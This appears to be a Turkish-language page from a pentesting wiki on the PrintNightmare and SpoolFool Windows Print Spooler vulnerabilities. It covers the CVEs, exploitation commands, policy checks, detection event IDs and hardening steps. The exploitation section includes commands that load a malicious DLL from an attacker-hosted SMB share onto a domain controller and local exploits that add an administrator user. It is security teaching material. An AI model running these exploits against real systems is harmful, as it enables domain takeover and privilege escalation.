# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (Windows Yazdırma Biriktiricisi RCE/LPE)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare, Windows **Yazdırma Biriktiricisi** hizmetindeki bir dizi güvenlik açığına verilen ortak addır. Bu açıklar, **SYSTEM olarak rastgele kod yürütülmesine** ve biriktiriciye RPC üzerinden erişilebildiğinde etki alanı denetleyicilerinde ve dosya sunucularında **uzaktan kod yürütülmesine (RCE)** olanak tanır. En çok istismar edilen CVE'ler **CVE-2021-1675** (başlangıçta LPE olarak sınıflandırılmıştı) ve **CVE-2021-34527** (tam RCE) olarak bilinir. **CVE-2021-34481 (“Point & Print”)** ve **CVE-2022-21999 (“SpoolFool”)** gibi sonraki güvenlik açıkları, saldırı yüzeyinin hâlâ tam olarak kapatılmadığını gösteriyor.

Biriktirici üzerinden **kimlik doğrulamayı zorlama / aktarma** konusuyla ilgileniyorsanız ( **sürücü tabanlı RCE/LPE** yerine), [yazıcı kimlik doğrulama zorlama istismarını ele alan bu diğer sayfaya](printers-spooler-service-abuse.md) göz atın. Bu sayfa, **SYSTEM olarak sürücü / DLL yüklemeye** odaklanmaktadır.

Ayrı **form-enumeration yığın taşması** ve yönetici artı `SeDebugPrivilege` gerektiren süreç içi erişilebilirlik sınırı için bkz. [çağıranın bildirdiği çıktı uzunlukları ve geriye doğru paketlenmiş dizeler](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Güvenlik açığı bulunan bileşenler ve CVE'ler

| Yıl | CVE | Kısa ad | İlkel | Notlar |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“PrintNightmare #1”|LPE|Haziran 2021 toplu güncelleştirmesinde yamalandı, ancak CVE-2021-34527 ile aşıldı|
|2021|CVE-2021-34527|“PrintNightmare”|RCE/LPE|`AddPrinterDriverEx`, kimliği doğrulanmış kullanıcıların uzak bir paylaşımdan sürücü DLL'si yüklemesine olanak tanır; Ağustos 2021 sonrasında bu işlem genellikle zayıflatılmış Point & Print ilkeleri gerektirir.|
|2021|CVE-2021-34481|“Nokta ve Yazdır”|LPE|Yönetici olmayan kullanıcıların imzasız sürücü yüklemesi|
|2022|CVE-2022-21999|“SpoolFool”|LPE|İsteğe bağlı dizin oluşturma → DLL yerleştirme – 2021 yamalarından sonra çalışır|

Bunların tümü **MS-RPRN / MS-PAR RPC yöntemlerinden** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) birini kötüye kullanır veya **Point & Print** içindeki güven ilişkilerine dayanır.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. İstismar teknikleri

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Uzak Etki Alanı Denetleyicisinin ele geçirilmesi (CVE-2021-34527)

Kimliği doğrulanmış ancak **ayrıcalıksız** bir etki alanı kullanıcısı, aşağıdaki yöntemle uzak bir biriktiricide (çoğunlukla DC) **NT AUTHORITY\SYSTEM** olarak rastgele DLL'leri çalıştırabilir:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Popüler PoC'ler arasında **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) ve Benjamin Delpy'nin **mimikatz** içindeki `misc::printnightmare / lsa::addsid` modülleri yer alır.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Yerel ayrıcalık yükseltme (desteklenen tüm Windows sürümleri, 2021-2024)

Aynı API, **yerel olarak** çağrılarak `C:\Windows\System32\spool\drivers\x64\3\` konumundan bir sürücü yüklenebilir ve SYSTEM ayrıcalıkları elde edilebilir:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Yamalanmış ana bilgisayarlarda modern triyaj

Tamamen güncellenmiş bir ana bilgisayarda, Windows artık yazıcı sürücüsü kurulumunu varsayılan olarak **yalnızca yöneticilere** sınırladığı için (10 Ağustos 2021'den beri `RestrictDriverInstallationToAdministrators=1`) genel PrintNightmare PoC'leri genellikle başarısız olur. Bir hedefe istismar aracı göndermeden önce, eski yazıcı dağıtımları için ortamın bu güvenlik değişikliğini geri alıp almadığını kontrol edin:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

En dikkat çekici iki zayıf değer genellikle şunlardır:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Linux'tan, PoC çalıştırmadan önce hedefin ilgili yazdırma RPC arayüzlerini sunduğunu hızlıca doğrulayın:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Bazı yeni genel araçlar, DLL göndermeden önce daha güvenli bir **kontrol/listeleme** iş akışı da sunar:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Düşük ayrıcalıklı bir kullanıcı olarak `RPC_E_ACCESS_DENIED` (`0x8001011b`) alırsanız, genellikle bir taşıma hatasıyla değil, 2021 sonrası varsayılan ayarla karşılaşıyorsunuzdur.

> Windows 11 22H2+ ve daha yeni istemci sürümlerinde, uzak yazdırma varsayılan olarak **TCP üzerinden RPC** kullanır ve **adlandırılmış kanallar üzerinden RPC** (`\PIPE\spoolss`) açıkça yeniden etkinleştirilmediği sürece devre dışıdır. Bazı eski PoC'ler ve laboratuvar notları hâlâ adlandırılmış kanala erişilebildiğini varsayar.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 “Yamalanmış” ağlarda Package Point & Print'in kötüye kullanılması

Birçok kurumsal ortam, yardım masası veya yazdırma sunucusu iş akışları yönetici olmayan kullanıcıların sürücü yüklemesini/güncellemesini gerektirmeye devam ettiği için, 2021'deki ilk yamalardan sonra da **ilke gereği savunmasız** kaldı. Uygulamada, saldırı planı şu hâle gelir:

- Güvenlik istemleri tamamen devre dışı bırakılmışsa, **klasik rastgele DLL ile PrintNightmare** hâlâ en kısa yoldur.
- `Only use Package Point and Print` etkinse, genellikle ham bir DLL bırakmak yerine **imzalı, paket uyumlu bir sürücü** yoluna geçmeniz gerekir.<sup>[[3]](#references)</sup>
- 2024 araştırmaları, **`Package Point and Print - Approved servers` ayarının tek başına kesin bir güven sınırı oluşturmadığını** gösterdi: saldırgan onaylı yazdırma sunucularından biri için ad çözümlemesini taklit edebilir veya ele geçirebilirse, kurbanlar yine de ilke denetimlerini karşılayan kötü amaçlı bir sunucuya yönlendirilebilir.<sup>[[4]](#references)</sup>
- UNC sıkılaştırmasını zorunlu RPC-over-SMB ile birleştirmek bile güvenilmez olabilir; çünkü modern istemciler **TCP üzerinden RPC'ye geri dönebilir**.<sup>[[4]](#references)</sup>

Bu nedenle modern PrintNightmare tarzı istismarlar, çoğu zaman 2021’deki özgün PoC’yi değiştirmeden yeniden kullanmaktan çok **kurumsal yazıcı dağıtım ilkelerini kötüye kullanmaya** dayanır.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – 2021 düzeltmelerini atlatma

Microsoft’un 2021 yamaları uzaktan sürücü yüklemeyi engelledi ancak **dizin izinlerini sıkılaştırmadı**. SpoolFool, `SpoolDirectory` parametresini kötüye kullanarak `C:\Windows\System32\spool\drivers\` altında isteğe bağlı bir dizin oluşturur, buraya bir yük DLL’si bırakır ve biriktirici hizmetini bunu yüklemeye zorlar:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> İstismar, Şubat 2022 güncellemelerinden önce, tamamen güncellenmiş Windows 7 → Windows 11 ve Server 2012R2 → 2022 sürümlerinde çalışır<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Tespit ve tehdit avcılığı

* **PrintService günlükleri** – *Microsoft-Windows-PrintService/Operational* kanalını etkinleştirin ve hem başarılı hem de başarısız denemelerde **316 Olay Kimliği** ni (sürücü eklendi/güncellendi; genellikle DLL adlarını içerir) izleyin. Şüpheli biriktirici modülü/sürücü yükleme hataları için **808/811 Olay Kimliği** ile birlikte değerlendirin.
* **Sysmon** – Üst süreç **spoolsv.exe** olduğunda `C:\Windows\System32\spool\drivers\*` içinde `Event ID 7` (görüntü yüklendi) veya `11/23` (dosya yazma/silme).
* **Süreç soy ağacı** – **spoolsv.exe** `cmd.exe`, `rundll32.exe`, PowerShell veya beklenmeyen, imzasız herhangi bir alt süreç başlattığında uyarı oluşturun.
* **Ağ telemetrisi** – `spoolsv.exe` tarafından saldırganın denetimindeki paylaşımlardan beklenmeyen SMB indirmeleri veya yazdırma sunucusu gibi davranmaması gereken sunuculardan gelen olağandışı yazıcı RPC trafiği, yüksek sinyalli ipuçlarıdır.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Azaltma ve güvenliği güçlendirme

1. **Yama uygulayın!** – Yazdırma Biriktiricisi hizmetinin yüklü olduğu her Windows ana bilgisayarına en güncel toplu güncelleştirmeyi uygulayın.
2. **Gerekli olmadığı yerlerde biriktirici hizmetini devre dışı bırakın**; özellikle Etki Alanı Denetleyicilerinde:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. Yerel yazdırmaya izin vermeyi sürdürürken **uzak bağlantıları engelleyin** – Grup İlkesi: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Nokta ve Yazdır özelliğini yalnızca yöneticilerin kullanmasını sağlayın** ; şu ayarı yapın:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Ayrıntılı yönergeler Microsoft KB5005652’de<sup>[[1]](#references)</sup>
5. İş gereksinimleri `RestrictDriverInstallationToAdministrators=0` ayarını zorunlu kılıyorsa, diğer tüm yazıcı ilkelerini yalnızca **kısmi bir azaltma** olarak değerlendirin. En azından **paket farkındalıklı sürücüleri** tercih edin, **Yalnızca Paket Noktası ve Yazdır’ı kullan** seçeneğini etkinleştirin ve **Paket Noktası ve Yazdır - Onaylı sunucular** ayarını açıkça belirtilen orman içi yazdırma sunucularıyla sınırlandırın.<sup>[[3]](#references)</sup>
6. Bozuk yazıcı eşlemelerini düzeltmek uğruna **yazıcı RPC gizliliğini geri almayın** . `RpcAuthnLevelPrivacyEnabled=0` ayarını yapan ortamlar, **CVE-2021-1678** için eklenen güvenlik güçlendirmesini geri alıyor demektir ve genellikle bir çalışma sırasında daha yakından incelenmelidir.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. İlgili araştırmalar / araçlar

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules) modülleri
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – `-check`, `-list` ve `-delete` modları bulunan standart Impacket uygulaması
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – yerleşik SMB aktarımı, birden çok hedef desteği ve hem `MS-RPRN` hem de `MS-PAR` modları bulunan sarmalayıcı
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – kendi savunmasız yazıcı sürücünüzü getirerek Paket Noktası ve Yazdır özelliğini kötüye kullanma
* SpoolFool açığı ve teknik incelemesi
* SpoolFool ve diğer yazdırma biriktiricisi hataları için 0patch mikro yamaları

Sürücü yüklemek yerine biriktirici aracılığıyla **kimlik doğrulamaya zorlamak** istiyorsanız [yazıcı biriktirici hizmetinin kötüye kullanılması](printers-spooler-service-abuse.md) bölümüne geçin.

---

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft – KB5005652: Yeni Nokta ve Yazdır varsayılan sürücü yükleme davranışını yönetme](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – Yazdırma Biriktiricisi Budalası: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – 2024'te PrintNightmare için uygulamalı bir kılavuz](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare henüz bitmedi](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Tersine Mühendislik ER 11'den Yararlanma (tam araştırma PDF'si)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
